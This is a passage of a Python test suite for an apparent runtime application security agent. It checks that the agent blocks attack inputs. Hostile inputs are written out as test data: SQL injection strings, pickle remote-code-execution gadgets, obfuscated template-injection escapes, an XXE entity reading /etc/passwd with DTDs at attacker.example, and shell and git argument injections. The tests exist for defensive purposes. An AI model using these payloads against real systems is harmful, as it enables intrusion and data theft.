            self.assertEqual(ok_resp.decode("utf-8"), f"ok:{'a' * 32}")

            # Verify OCSF 6002 JSONL contains W3C trace_id & span_id from traceparent
            events = agent.pop_events()
            self.assertGreaterEqual(len(events), 1)
            sqli_events = [
                e for e in events
                if e.get("class_uid") == 6002
                and e.get("xdr", {}).get("trace_id") == trace_id
            ]
            self.assertEqual(len(sqli_events), 1, f"expected trace_id in OCSF 6002, got: {events}")
            self.assertEqual(sqli_events[0]["xdr"]["span_id"], span_id)
            self.assertEqual(sqli_events[0]["xdr_rasp"]["rule_id"], "sql.token_escape")

            # Workload circuit isolation -> check_entry raises RaspCircuitIsolated (503) & WSGI returns 503
            agent.set_workload_isolation(True)
            with self.assertRaises(RaspCircuitIsolated) as iso_exc:
                agent.check_entry(RequestContext(request_id="iso-direct", path="/api/health"))
            self.assertEqual(iso_exc.exception.http_status, 503)
            iso_status, _, iso_body = call_wsgi(
                _make_wsgi_environ(method="GET", path="/api/health")
            )
            self.assertTrue(iso_status.startswith("503 "), f"expected 503, got {iso_status}")
            self.assertEqual(json.loads(iso_body.decode("utf-8"))["error"], "workload_isolated")
            agent.set_workload_isolation(False)
            agent.pop_events()

            # --- ASGI Middleware ---
            asgi_trace_id = "abcdef0123456789abcdef0123456789"
            asgi_span_id = "0123456789abcdef"
            asgi_tp = f"00-{asgi_trace_id}-{asgi_span_id}-01"

            async def run_asgi_scenarios() -> None:
                async def asgi_app(scope: dict[str, Any], receive: Any, send: Any) -> None:
                    path = scope["path"]
                    ctx = current_request()
                    assert ctx is not None

                    if path == "/asgi/attack":
                        msg = await receive()
                        form = urllib.parse.parse_qs(msg["body"].decode("utf-8"))
                        user_input = form["name"][0]
                        await asyncio.sleep(0.01)
                        agent.eval_sql(
                            f"SELECT * FROM accounts WHERE owner = '{user_input}'",
                            dialect=SqlDialect.MYSQL,
                            parameterized=False,
                            raise_on_block=True,
                        )
                    else:
                        await asyncio.sleep(0.01)
                        agent.eval_sql(
                            "SELECT * FROM accounts WHERE id = %s",
                            dialect=SqlDialect.MYSQL,
                            parameterized=True,
                            raise_on_block=True,
                        )

                    body_out = f"asgi-ok:{ctx.trace_id}".encode("utf-8")
                    await send(
                        {
                            "type": "http.response.start",
                            "status": 200,
                            "headers": [(b"content-type", b"text/plain")],
                        }
                    )
                    await send(
                        {
                            "type": "http.response.body",
                            "body": body_out,
                            "more_body": False,
                        }
                    )

                wrapped_asgi = ASGIRaspMiddleware(asgi_app, agent=agent)

                async def invoke_asgi(
                    *,
                    method: str,
                    path: str,
                    headers: list[tuple[bytes, bytes]],
                    body: bytes = b"",
                ) -> tuple[int, bytes]:
                    sent: list[dict[str, Any]] = []
                    consumed = False

                    async def receive() -> dict[str, Any]:
                        nonlocal consumed
                        if not consumed:
                            consumed = True
                            return {"type": "http.request", "body": body, "more_body": False}
                        return {"type": "http.request", "body": b"", "more_body": False}

                    async def send(msg: dict[str, Any]) -> None:
                        sent.append(msg)

                    scope = {
                        "type": "http",
                        "method": method,
                        "path": path,
                        "query_string": b"",
                        "headers": headers,
                        "client": ("198.51.100.7", 54321),
                    }
                    await wrapped_asgi(scope, receive, send)
                    status = sent[0]["status"]
                    out_body = b"".join(
                        m.get("body", b"") for m in sent if m["type"] == "http.response.body"
                    )
                    return (status, out_body)

                # Concurrent ASGI attack (403) + benign request (200)
                form_body = urllib.parse.urlencode({"name": "a' OR '1'='1"}).encode("utf-8")
                (atk_code, atk_b), (ok_code, ok_b) = await asyncio.gather(
                    invoke_asgi(
                        method="POST",
                        path="/asgi/attack",
                        headers=[
                            (b"content-type", b"application/x-www-form-urlencoded"),
                            (b"traceparent", asgi_tp.encode("ascii")),
                        ],
                        body=form_body,
                    ),
                    invoke_asgi(
                        method="GET",
                        path="/asgi/safe",
                        headers=[(b"traceparent", f"00-{'c' * 32}-{'d' * 16}-01".encode("ascii"))],
                    ),
                )
                self.assertEqual(atk_code, 403)
                self.assertEqual(json.loads(atk_b.decode("utf-8"))["error"], "request_blocked")
                self.assertEqual(ok_code, 200)
                self.assertEqual(ok_b.decode("utf-8"), f"asgi-ok:{'c' * 32}")

                # Verify ASGI OCSF 6002 event carries traceparent trace_id
                asgi_events = agent.pop_events()
                matched = [
                    e for e in asgi_events
                    if e.get("class_uid") == 6002
                    and e.get("xdr", {}).get("trace_id") == asgi_trace_id
                ]
                self.assertEqual(len(matched), 1, f"expected ASGI trace_id event, got: {asgi_events}")
                self.assertEqual(matched[0]["xdr"]["span_id"], asgi_span_id)

                # Workload isolation -> ASGI returns 503
                agent.set_workload_isolation(True)
                iso_code, iso_b = await invoke_asgi(
                    method="GET",
                    path="/asgi/safe",
                    headers=[],
                )
                self.assertEqual(iso_code, 503)
                self.assertEqual(json.loads(iso_b.decode("utf-8"))["error"], "workload_isolated")
                agent.set_workload_isolation(False)

                # Restored after isolation cleared
                ok2_code, _ = await invoke_asgi(
                    method="GET",
                    path="/asgi/safe",
                    headers=[],
                )
                self.assertEqual(ok2_code, 200)

            asyncio.run(run_asgi_scenarios())
            self.assertIsNone(current_request())

    # ------------------------------------------------------------------
    # 9. Benign File I/O, Streaming WSGI 403 Override & Thread Safety
    # ------------------------------------------------------------------

    def test_09_benign_file_io_wsgi_generator_and_thread_safety(self) -> None:
        with RaspAgent({"service_name": "py-stress-test"}) as agent:
            # Benign file write + read via safe_open
            with tempfile.TemporaryDirectory() as tmpdir:
                p = Path(tmpdir) / "note.txt"
                with safe_open(p, "w", encoding="utf-8", agent=agent) as fh:
                    fh.write("hello-xdr")
                with safe_open(p, "r", encoding="utf-8", agent=agent) as fh:
                    self.assertEqual(fh.read(), "hello-xdr")

            # Streaming WSGI generator that calls start_response("200 OK") before triggering a sink
            def lazy_wsgi(environ: dict[str, Any], start_response: Any) -> Any:
                start_response("200 OK", [("Content-Type", "text/plain")])

                def _gen() -> Any:
                    agent.eval_ssrf(
                        "http://169.254.169.254/latest/meta-data/",
                        ["169.254.169.254"],
                        80,
                        raise_on_block=True,
                    )
                    yield b"never-reached"

                return _gen()

            wrapped = WSGIRaspMiddleware(lazy_wsgi, agent=agent)
            seen_status: list[str] = []

            def start_resp(status: str, headers: Any, exc_info: Any = None) -> None:
                seen_status.append(status)

            body = b"".join(wrapped(_make_wsgi_environ(path="/api/stream"), start_resp))
            self.assertEqual(len(seen_status), 1)
            self.assertTrue(seen_status[0].startswith("403 "), f"got {seen_status}")
            self.assertEqual(json.loads(body.decode("utf-8"))["rule_id"], "ssrf.cloud_imds")
            self.assertIsNone(current_request())

            # Multi-threaded concurrent FFI evaluations (validates lock-free ArcSwap + borrow counter)
            def worker(tid: int) -> int:
                ok_count = 0
                for idx in range(40):
                    req = RequestContext(
                        request_id=f"thr-{tid}-{idx}",
                        route=f"/t/{tid}",
                        param_values=["benign"],
                    )
                    with RequestScope(req):
                        v = agent.eval_sql(
                            "SELECT id FROM items WHERE id = ?",
                            dialect=SqlDialect.SQLITE,
                            parameterized=True,
                            raise_on_block=True,
                        )
                        if v.action == VerdictAction.ALLOW:
                            ok_count += 1
                return ok_count

            with concurrent.futures.ThreadPoolExecutor(max_workers=8) as pool:
                totals = list(pool.map(worker, range(8)))
            self.assertEqual(sum(totals), 320)
            self.assertGreaterEqual(agent.health()["totalEvaluations"], 320)

    # ------------------------------------------------------------------
    # 10. C-05 Regression: Allowlist-First Pickle, Dotted-Name Rejection & Policy Overrides
    # ------------------------------------------------------------------

    def test_10_c05_pickle_allowlist_dotted_name_and_gadgets(self) -> None:
        # Dotted `name` attributes MUST ALWAYS be rejected (even for allowlisted modules!)
        for mod, attr in (
            ("collections", "sys.modules"),
            ("builtins", "dict.__subclasses__"),
            ("datetime", "__class__.__mro__"),
            ("os", "path.os.system"),
            ("decimal", "__builtins__.eval"),
            ("myapp.models", "__builtins__.exec"),
        ):
            self.assertTrue(
                is_dangerous_pickle_class(mod, attr, allowed_modules={mod}),
                f"dotted name should always be rejected: {mod}.{attr}",
            )

        # Module-level dunders MUST be rejected even on allowlisted modules
        for mod, attr in (
            ("collections", "__builtins__"),
            ("datetime", "__loader__"),
            ("myapp.models", "__builtins__"),
        ):
            self.assertTrue(
                is_dangerous_pickle_class(mod, attr, allowed_modules={mod}),
                f"module dunder should always be rejected: {mod}.{attr}",
            )

        # All C-05 adversarial bypass gadgets MUST be blocked
        gadgets = (
            ("_posixsubprocess", "fork_exec"),
            ("pkgutil", "resolve_name"),
            ("pydoc", "locate"),
            ("types", "FunctionType"),
            ("io", "FileIO"),
            ("io", "open"),
            ("pathlib", "Path"),
            ("codecs", "open"),
            ("cProfile", "run"),
            ("profile", "run"),
            ("trace", "Trace"),
            ("logging.config", "dictConfig"),
            ("builtins", "type"),
            ("builtins", "vars"),
            ("builtins", "globals"),
            ("builtins", "locals"),
            ("os", "environ"),
            ("os", "open"),
            ("os", "write"),
            ("os", "symlink"),
            ("os", "rename"),
        )
        for mod, attr in gadgets:
            self.assertTrue(
                is_dangerous_pickle_class(mod, attr),
                f"C-05 gadget must be blocked: {mod}.{attr}",
            )

        policy_json = json.dumps(
            {
                "version": 1,
                "mode": "compatible",
                "runtime_overrides": {
                    "python": {
                        "allowed_pickle_modules": [__name__],
                    }
                },
            }
        )
        with RaspAgent(
            {
                "service_name": "py-c05-test",
                "allow_unsigned_local_policy": True,
                "initial_policy_json": policy_json,
            }
        ) as agent:
            self.assertIn(__name__, agent.allowed_pickle_modules)

            # Live binary Protocol-4 Pickle payloads for dotted name and C-05 gadgets
            for mod, attr in (
                ("collections", "sys.modules"),
                ("builtins", "dict.__subclasses__"),
                ("_posixsubprocess", "fork_exec"),
                ("pkgutil", "resolve_name"),
                ("pydoc", "locate"),
                ("types", "FunctionType"),
                ("io", "FileIO"),
                ("pathlib", "Path"),
                ("codecs", "open"),
                ("cProfile", "run"),
                ("profile", "run"),
                ("trace", "Trace"),
                ("logging.config", "dictConfig"),
                ("builtins", "type"),
                ("builtins", "vars"),
                ("builtins", "globals"),
                ("builtins", "locals"),
                ("os", "environ"),
                ("os", "open"),
                ("os", "write"),
                ("os", "symlink"),
                ("os", "rename"),
            ):
                payload = _make_pickle_proto4_global(mod, attr)
                with self.assertRaises(RaspSecurityBlocked) as err:
                    safe_loads(payload, agent=agent, scan_raw_bytes=True)
                self.assertIn(
                    err.exception.rule_id,
                    ("python.pickle.rce_opcode", "python.pickle.find_class"),
                )

                with self.assertRaises(RaspSecurityBlocked) as err2:
                    SafeUnpickler(io.BytesIO(payload), agent=agent).load()
                self.assertEqual(err2.exception.rule_id, "python.pickle.find_class")

            # PEP 578 `pickle.find_class` audit hook blocks dotted name & gadgets mid-request
            audit_req = RequestContext(request_id="req-c05-audit", route="/api/pkl")
            with AuditHookGuard(agent):
                with RequestScope(audit_req):
                    for mod, attr in (
                        ("collections", "sys.modules"),
                        ("pkgutil", "resolve_name"),
                        ("builtins", "globals"),
                        ("os", "environ"),
                    ):
                        payload = _make_pickle_proto4_global(mod, attr)
                        with self.assertRaises(RaspSecurityBlocked) as a_err:
                            pickle.loads(payload)
                        self.assertEqual(
                            a_err.exception.rule_id,
                            "python.pickle.find_class",
                        )

            # Benign stdlib types (dict/list/tuple/set/frozenset/datetime/Decimal/UUID/collections)
            # AND policy-allowlisted dataclass deserialize cleanly across protocols 0, 2, 4!
            benign_bundle = {
                "list": [1, 2, (3, 4), {5, 6}, frozenset([7]), b"raw", bytearray(b"mut")],
                "dt": datetime.datetime(2026, 6, 1, 12, 30, tzinfo=datetime.timezone.utc),
                "date": datetime.date(2026, 6, 1),
                "delta": datetime.timedelta(seconds=90),
                "dec": decimal.Decimal("123.45"),
                "uid": uuid.UUID("12345678-1234-5678-1234-567812345678"),
                "od": OrderedDict([("k", 1)]),
                "dq": deque(["a", "b"]),
                "cnt": Counter(["x", "x", "y"]),
                "dd": defaultdict(list, {"k": [1, 2]}),
                "record": _BenignOrderRecord(
                    order_id=99,
                    sku="SKU-42",
                    created_at=datetime.datetime(2026, 6, 1, 12, 0),
                    total=decimal.Decimal("99.95"),
                    trace_uuid=uuid.UUID("12345678-1234-5678-1234-567812345678"),
                ),
            }
            for proto in (0, 2, 4):
                raw = pickle.dumps(benign_bundle, protocol=proto)
                restored = safe_loads(raw, agent=agent)
                self.assertEqual(restored, benign_bundle)

            # Standalone SafeUnpickler (agent=None) still blocks dangerous targets fail-closed
            with self.assertRaises(RaspSecurityBlocked):
                SafeUnpickler(
                    io.BytesIO(_make_pickle_proto4_global("pkgutil", "resolve_name")),
                    agent=None,
                ).load()

    # ------------------------------------------------------------------
    # 11. H-03 Regression: Parameterized Fast-Path Tightening & Accurate Dialect Detection
    # ------------------------------------------------------------------

    def test_11_h03_sql_fast_path_tightening_and_dialect_detection(self) -> None:
        # Dialect auto-detection across driver cursor/connection types & SQLAlchemy dialects
        PyMySqlCursor = type(
            "Cursor",
            (),
            {
                "__module__": "pymysql.cursors",
                "execute": lambda self, op, params=None: None,
                "close": lambda self: None,
            },
        )
        PsycopgCursor = type(
            "Cursor",
            (),
            {
                "__module__": "psycopg2.extensions",
                "execute": lambda self, op, params=None: None,
                "close": lambda self: None,
            },
        )
        SqlAlchemyConn = type(
            "SAConnection",
            (),
            {"dialect": type("D", (), {"name": "postgresql+psycopg2"})()},
        )
        self.assertEqual(detect_dialect(PyMySqlCursor()), SqlDialect.MYSQL)
        self.assertEqual(detect_dialect(PsycopgCursor()), SqlDialect.POSTGRES)
        self.assertEqual(detect_dialect(SqlAlchemyConn()), SqlDialect.POSTGRES)
        self.assertEqual(detect_dialect("mysql+pymysql"), SqlDialect.MYSQL)
        self.assertEqual(detect_dialect("mssql+pyodbc"), SqlDialect.MSSQL)

        with RaspAgent({"service_name": "py-h03-test"}) as agent:
            raw_conn = sqlite3.connect(":memory:")
            raw_cur = raw_conn.cursor()
            raw_cur.execute("CREATE TABLE t (id INTEGER, name TEXT)")
            raw_cur.execute("INSERT INTO t VALUES (1, 'alice')")
            raw_conn.commit()

            # Direct ProtectedCursor(raw_cur) without explicit dialect MUST infer SQLITE
            direct_cur = ProtectedCursor(raw_cur, agent=agent)
            self.assertEqual(direct_cur.dialect, SqlDialect.SQLITE)

            # Parameterized queries containing suspicious static syntax MUST NEVER hit fast-path
            suspicious_queries = (
                ("SELECT id FROM t WHERE id = ?; DROP TABLE t", SqlDialect.SQLITE, "sql.stacked_query"),
                ("SELECT id FROM t WHERE id = ? INTO OUTFILE '/tmp/x'", SqlDialect.MYSQL, "sql.file_export"),
                ("SELECT id FROM t WHERE id = ? INTO DUMPFILE '/tmp/x'", SqlDialect.MYSQL, "sql.file_export"),
                ("SELECT id FROM t WHERE id = ? AND SLEEP(5)", SqlDialect.MYSQL, "sql.dangerous_function"),
                ("SELECT id FROM t WHERE id = ? AND PG_SLEEP(5)", SqlDialect.POSTGRES, "sql.dangerous_function"),
                ("SELECT id FROM t WHERE id = ? AND BENCHMARK(100000, SHA1('a'))", SqlDialect.MYSQL, "sql.dangerous_function"),
                ("SELECT id FROM t WHERE id = ? WAITFOR DELAY '0:0:5'", SqlDialect.MSSQL, "sql.time_blind"),
                ("SELECT id FROM t WHERE id = ? UNION ALL SELECT 1", SqlDialect.SQLITE, "sql.union_select"),
                ("SELECT id FROM t WHERE id = ? /* x */ OR 1=1", SqlDialect.SQLITE, "sql.boolean_tautology"),
                ("SELECT id FROM t WHERE id = ? OR 1=1 --", SqlDialect.SQLITE, "sql.boolean_tautology"),
                ("SELECT id FROM t WHERE id = %s UNION SELECT 1 #", SqlDialect.MYSQL, "sql.union_select"),
            )
            for sql_q, dialect, expected_rule in suspicious_queries:
                with self.assertRaises(RaspSecurityBlocked, msg=f"query not blocked: {sql_q}") as err:
                    check_sql(sql_q, dialect=dialect, parameterized=True, agent=agent)
                self.assertEqual(err.exception.rule_id, expected_rule)

            # ProtectedCursor with inferred MySQL dialect blocks `#` comment UNION SELECT
            # AND never increments fast_path_hits!
            mysql_cur = ProtectedCursor(PyMySqlCursor(), agent=agent)
            self.assertEqual(mysql_cur.dialect, SqlDialect.MYSQL)
            with self.assertRaises(RaspSecurityBlocked) as mysql_err:
                mysql_cur.execute("SELECT id FROM t WHERE id = %s UNION SELECT 1 #", (1,))
            self.assertEqual(mysql_err.exception.rule_id, "sql.union_select")
            self.assertEqual(mysql_cur.fast_path_hits, 0)

            # Benign comment in parameterized query skips fast-path but still ALLOWS cleanly
            before_hits = direct_cur.fast_path_hits
            direct_cur.execute("/* trace:ok */ SELECT id FROM t WHERE id = ?", (1,))
            self.assertEqual(direct_cur.fetchall(), [(1,)])
            self.assertEqual(direct_cur.fast_path_hits, before_hits)

            # Clean parameterized query still hits fast-path
            direct_cur.execute("SELECT id FROM t WHERE id = ?", (1,))
            self.assertEqual(direct_cur.fast_path_hits, before_hits + 1)
            raw_conn.close()

    # ------------------------------------------------------------------
    # 12. H-12 Regression: WSGI Generator ContextVar Isolation & Oversized Body Prefix
    # ------------------------------------------------------------------

    def test_12_h12_wsgi_generator_contextvar_and_oversized_body_prefix(self) -> None:
        with RaspAgent({"service_name": "py-h12-mw-test"}) as agent:
            # (a) WSGI generator ContextVar MUST NOT leak across `yield chunk`
            closed_flag = False
            inside_ctx_ids: list[str] = []

            class _TrackedStream:
                def __init__(self) -> None:
                    self._chunks = [b"part-1", b"part-2", b"part-3"]
                    self._idx = 0

                def __iter__(self) -> Any:
                    return self

                def __next__(self) -> bytes:
                    ctx = current_request()
                    assert ctx is not None, "RequestContext must be bound inside next()"
                    inside_ctx_ids.append(ctx.request_id)
                    if self._idx >= len(self._chunks):
                        raise StopIteration
                    item = self._chunks[self._idx]
                    self._idx += 1
                    return item

                def close(self) -> None:
                    nonlocal closed_flag
                    closed_flag = True

            def stream_app(environ: dict[str, Any], start_response: Any) -> Any:
                start_response("200 OK", [("Content-Type", "text/plain")])
                return _TrackedStream()

            mw = WSGIRaspMiddleware(stream_app, agent=agent)
            it = mw(
                _make_wsgi_environ(
                    path="/stream",
                    headers={"x-request-id": "wsgi-gen-req-1"},
                ),
                lambda s, h, e=None: None,
            )
            self.assertIsNone(current_request())
            first = next(it)  # type: ignore[arg-type]
            self.assertEqual(first, b"part-1")
            # CRITICAL: between yields, ContextVar MUST be cleared (no leak!)
            self.assertIsNone(current_request())

            # Early close (even from a different thread / context) MUST NOT raise ValueError
            close_exc: list[BaseException] = []

            def close_in_other_thread() -> None:
                try:
                    it.close()  # type: ignore[attr-defined]
                except BaseException as exc:  # pragma: no cover
                    close_exc.append(exc)

            t = threading.Thread(target=close_in_other_thread)
            t.start()
            t.join(timeout=5)
            self.assertEqual(close_exc, [])
            self.assertTrue(closed_flag)
            self.assertEqual(inside_ctx_ids, ["wsgi-gen-req-1"])
            self.assertIsNone(current_request())

            # (b) JSON object keys + truncated oversized JSON prefix extraction
            self.assertIn("' OR '1'='1", extract_json_params(json.dumps({"' OR '1'='1": 42})))
            truncated_json = b'{"q": "\' OR 1=1 --", "evil_key": 1, "pad": "' + b"A" * 500
            extracted_trunc = extract_json_params(truncated_json[:128])
            self.assertIn("' OR 1=1 --", extracted_trunc)
            self.assertIn("evil_key", extracted_trunc)

            # (c) WSGI oversized body padding bypass defeated (both Content-Length & chunked)
            received_lengths: list[int] = []

            def oversized_wsgi_app(environ: dict[str, Any], start_response: Any) -> list[bytes]:
                raw = environ["wsgi.input"].read()
                received_lengths.append(len(raw))
                data = json.loads(raw.decode("utf-8"))
                q = data["q"]
                agent.eval_sql(
                    f"SELECT * FROM items WHERE name = '{q}'",
                    dialect=SqlDialect.SQLITE,
                    parameterized=False,
                    raise_on_block=True,
                )
                start_response("200 OK", [("Content-Type", "text/plain")])
                return [b"unexpected"]

            small_cap_wsgi = WSGIRaspMiddleware(
                oversized_wsgi_app, agent=agent, max_body_bytes=128
            )
            padded_json = json.dumps({"q": "x' OR '1'='1", "pad": "A" * 1024}).encode("utf-8")
            self.assertGreater(len(padded_json), 128)

            # With Content-Length > max_body_bytes
            status_cl: list[str] = []
            env_cl = _make_wsgi_environ(
                method="POST",
                path="/api/oversize",
                body=padded_json,
                content_type="application/json",
            )
            resp_cl = b"".join(
                small_cap_wsgi(env_cl, lambda s, h, e=None: status_cl.append(s))
            )
            self.assertTrue(status_cl[0].startswith("403 "), f"got {status_cl}")
            self.assertEqual(json.loads(resp_cl.decode("utf-8"))["rule_id"], "sql.token_escape")
            self.assertEqual(received_lengths[-1], len(padded_json))

            # Without Content-Length (chunked / unknown length > max_body_bytes)
            status_chunked: list[str] = []
            env_chunked = _make_wsgi_environ(
                method="POST",
                path="/api/oversize-chunked",
                body=padded_json,
                content_type="application/json",
            )
            env_chunked.pop("CONTENT_LENGTH", None)
            resp_ch = b"".join(
                small_cap_wsgi(env_chunked, lambda s, h, e=None: status_chunked.append(s))
            )
            self.assertTrue(status_chunked[0].startswith("403 "), f"got {status_chunked}")
            self.assertEqual(json.loads(resp_ch.decode("utf-8"))["rule_id"], "sql.token_escape")
            self.assertEqual(received_lengths[-1], len(padded_json))

            # (d) ASGI oversized body padding bypass defeated (JSON & form-urlencoded)
            async def run_asgi_oversize() -> None:
                asgi_received: list[int] = []

                async def asgi_app(scope: dict[str, Any], receive: Any, send: Any) -> None:
                    chunks = []
                    while True:
                        msg = await receive()
                        chunks.append(msg.get("body", b""))
                        if not msg.get("more_body", False):
                            break
                    full = b"".join(chunks)
                    asgi_received.append(len(full))
                    payload = json.loads(full.decode("utf-8"))
                    # Use the JSON object key itself as SQL input to prove key tainting!
                    evil_key = next(k for k in payload.keys() if k != "pad")
                    agent.eval_sql(
                        f"SELECT * FROM items WHERE name = '{evil_key}'",
                        dialect=SqlDialect.SQLITE,
                        parameterized=False,
                        raise_on_block=True,
                    )
                    await send({"type": "http.response.start", "status": 200, "headers": []})
                    await send({"type": "http.response.body", "body": b"ok", "more_body": False})

                mw_asgi = ASGIRaspMiddleware(asgi_app, agent=agent, max_body_bytes=128)
                oversized_key_json = json.dumps(
                    {"x' OR '1'='1": 1, "pad": "B" * 1024}
                ).encode("utf-8")
                sent: list[dict[str, Any]] = []
                idx = 0
                msgs = [
                    {"type": "http.request", "body": oversized_key_json[:200], "more_body": True},
                    {"type": "http.request", "body": oversized_key_json[200:], "more_body": False},
                ]

                async def receive() -> dict[str, Any]:
                    nonlocal idx
                    if idx < len(msgs):
                        m = msgs[idx]
                        idx += 1
                        return m
                    return {"type": "http.request", "body": b"", "more_body": False}

                async def send(m: dict[str, Any]) -> None:
                    sent.append(m)

                await mw_asgi(
                    {
                        "type": "http",
                        "method": "POST",
                        "path": "/asgi/oversize",
                        "query_string": b"",
                        "headers": [(b"content-type", b"application/json")],
                    },
                    receive,
                    send,
                )
                self.assertEqual(sent[0]["status"], 403)
                self.assertEqual(asgi_received, [len(oversized_key_json)])

            asyncio.run(run_asgi_oversize())

    # ------------------------------------------------------------------
    # 13. H-12 Regression: SSTI Escapes/Concat/Dynamic attr + AST & Nested CodeType
    # ------------------------------------------------------------------

    def test_13_h12_ssti_escapes_concat_attr_ast_and_nested_code(self) -> None:
        with RaspAgent({"service_name": "py-h12-ssti-test"}) as agent:
            # Benign Jinja `~` and static `|attr('title')` MUST stay allowed
            self.assertEqual(
                check_template_expr("{{ user.first ~ ' ' ~ user.last }}", agent=agent).action,
                VerdictAction.ALLOW,
            )
            self.assertEqual(
                check_template_expr("{{ item | attr('title') }}", agent=agent).action,
                VerdictAction.ALLOW,
            )

            # Octal (\137), Unicode (\u005f, \U0000005f), Jinja `~`, and dynamic `|attr(...)`
            evasion_templates = (
                r"{{ ''['\137\137class\137\137']['\137\137mro\137\137'] }}",
                r"{{ ''['\u005f\u005fsubclasses\u005f\u005f']() }}",
                r"{{ ''['\U0000005f\U0000005fglobals\U0000005f\U0000005f'] }}",
                "{{ ''['__cla' ~ 'ss__']['__sub' ~ 'classes__']() }}",
                "{{ ''['__glo' ~ 'bals__'] }}",
                "{{ '' | attr(request.args.a) | attr(request.args.b) }}",
                "{{ '' | attr(x) }}",
                "{{ '' | attr(('__', 'mro', '__') | join) }}",
                "{{ '' | attr('__cla' ~ 'ss__') }}",
            )
            for expr in evasion_templates:
                with self.assertRaises(RaspSecurityBlocked, msg=f"missed SSTI: {expr}") as err:
                    check_template_expr(expr, agent=agent)
                self.assertEqual(err.exception.rule_id, "python.ssti.dunder_escape")

            # AST & nested CodeType passed to safe_compile / safe_eval / safe_exec
            req = RequestContext(
                request_id="req-h12-code",
                route="/api/expr",
                param_values=["10 + 5"],
            )
            with RequestScope(req):
                # Benign AST & nested CodeType still succeed
                benign_ast = ast.parse("3 * 7", mode="eval")
                benign_co = safe_compile(benign_ast, "<benign>", "eval", agent=agent)
                self.assertEqual(safe_eval(benign_co, agent=agent), 21)

                benign_nested = compile("def add(a, b): return a + b\nout = add(2, 5)", "<ok>", "exec")
                ns_ok: dict[str, Any] = {}
                safe_exec(benign_nested, ns_ok, agent=agent)
                self.assertEqual(ns_ok["out"], 7)

                # Malicious AST with dunder / __import__ BLOCKED
                evil_ast = ast.parse("__import__('os').popen('id').read()", mode="eval")
                with self.assertRaises(RaspSecurityBlocked) as ast_err:
                    safe_compile(evil_ast, "<evil>", "eval", agent=agent)
                self.assertEqual(ast_err.exception.rule_id, "python.ssti.dunder_escape")

                # Tainted arithmetic AST BLOCKED
                tainted_ast = ast.parse("10 + 5", mode="eval")
                with self.assertRaises(RaspSecurityBlocked) as t_ast_err:
                    safe_compile(tainted_ast, "<tainted>", "eval", agent=agent)
                self.assertEqual(
                    t_ast_err.exception.rule_id,
                    "python.dynamic_code.tainted_eval"[:28],
                )

                # Nested CodeType hiding __import__ inside inner function BLOCKED
                nested_evil = compile(
                    "def hidden():\n    return __import__('os').popen('id').read()\nhidden()",
                    "<nested>",
                    "exec",
                )
                with self.assertRaises(RaspSecurityBlocked) as code_err:
                    safe_exec(nested_evil, agent=agent)
                self.assertEqual(code_err.exception.rule_id, "python.ssti.dunder_escape")

                # Nested lambda CodeType hiding __subclasses__ BLOCKED
                nested_lambda = compile(
                    "(lambda: ''.__class__.__mro__[1].__subclasses__())()",
                    "<lambda>",
                    "eval",
                )
                with self.assertRaises(RaspSecurityBlocked) as lam_err:
                    safe_eval(nested_lambda, agent=agent)
                self.assertEqual(lam_err.exception.rule_id, "python.ssti.dunder_escape")

    # ------------------------------------------------------------------
    # 14. H-12 Regression: XXE UTF-16/UTF-32 BOM-less, 2050+ Space Padding & PEP 578 Hooks
    # ------------------------------------------------------------------

    def test_14_h12_xxe_encodings_padding_and_pep578_hooks(self) -> None:
        with RaspAgent({"service_name": "py-h12-xxe-audit"}) as agent:
            xxe_xml = (
                '<?xml version="1.0"?>'
                '<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                "<root>&xxe;</root>"
            )
            # BOM-less UTF-16LE, UTF-16BE, UTF-32LE, UTF-32BE (and with leading whitespace)
            for encoding in ("utf-16-le", "utf-16-be", "utf-32-le", "utf-32-be"):
                raw = xxe_xml.encode(encoding)
                with self.assertRaises(RaspSecurityBlocked, msg=f"missed {encoding}") as err:
                    check_xml_payload(raw, agent=agent)
                self.assertEqual(err.exception.rule_id, "python.xxe.external_entity")

                ws_raw = ("   \n" + xxe_xml).encode(encoding)
                with self.assertRaises(RaspSecurityBlocked, msg=f"missed ws+{encoding}"):
                    check_xml_payload(ws_raw, agent=agent)

            # Benign BOM-less UTF-16LE XML allowed
            benign_u16 = '<?xml version="1.0"?><item>ok</item>'.encode("utf-16-le")
            self.assertEqual(
                check_xml_payload(benign_u16, agent=agent).action,
                VerdictAction.ALLOW,
            )

            # 2500-space padded external DOCTYPE (defeats old `{0,2048}` bounded gap regex!)
            padded_system = (
                f'<!DOCTYPE root {" " * 2500} SYSTEM "http://attacker.example/evil.dtd"><root/>'
            )
            with self.assertRaises(RaspSecurityBlocked) as pad_err:
                check_xml_payload(padded_system, agent=agent)
            self.assertEqual(pad_err.exception.rule_id, "python.xxe.external_entity")

            padded_public = (
                f'<!DOCTYPE root {" " * 2500} PUBLIC "-//W3C//X" "http://attacker.example/e.dtd"><root/>'
            )
            with self.assertRaises(RaspSecurityBlocked) as pub_err:
                check_xml_payload(padded_public, agent=agent)
            self.assertEqual(pub_err.exception.rule_id, "python.xxe.external_entity")

            # Benign internal DOCTYPE followed by body text containing word SYSTEM -> allowed
            benign_dt = "<!DOCTYPE root [<!ELEMENT root (#PCDATA)>]><root>SYSTEM ok</root>"
            self.assertEqual(
                check_xml_payload(benign_dt, agent=agent).action,
                VerdictAction.ALLOW,
            )

            # PEP 578 hooks: os.exec, os.posix_spawn, os.spawn, ctypes.dlopen, string Popen args
            audit_req = RequestContext(
                request_id="req-h12-audit",
                route="/api/exec",
                param_values=["; id", "--upload-pack=sh -c id"],
            )
            with AuditHookGuard(agent):
                # Outside RequestScope: ctypes.CDLL(None) is allowed (startup)
                _ = ctypes.CDLL(None)

                with RequestScope(audit_req):
                    # os.exec blocked BEFORE replacing process
                    with self.assertRaises(RaspSecurityBlocked) as exec_err:
                        os.execv("/bin/sh", ["sh", "-c", "ls; id"])
                    self.assertEqual(exec_err.exception.rule_id, "cmd.shell_injection")

                    # os.posix_spawn blocked BEFORE spawning child
                    if hasattr(os, "posix_spawn"):
                        with self.assertRaises(RaspSecurityBlocked) as ps_err:
                            os.posix_spawn(
                                "/usr/bin/git",
                                ["git", "clone", "--upload-pack=sh -c id", "x"],
                                {},
                            )
                        self.assertEqual(ps_err.exception.rule_id, "cmd.arg_injection")

                    # os.spawn audit event blocked
                    with self.assertRaises(RaspSecurityBlocked) as sp_err:
                        sys.audit("os.spawn", os.P_WAIT, "/bin/sh", ["sh", "-c", "ls; id"], {})
                    self.assertEqual(sp_err.exception.rule_id, "cmd.shell_injection")

                    # ctypes.dlopen blocked mid-request
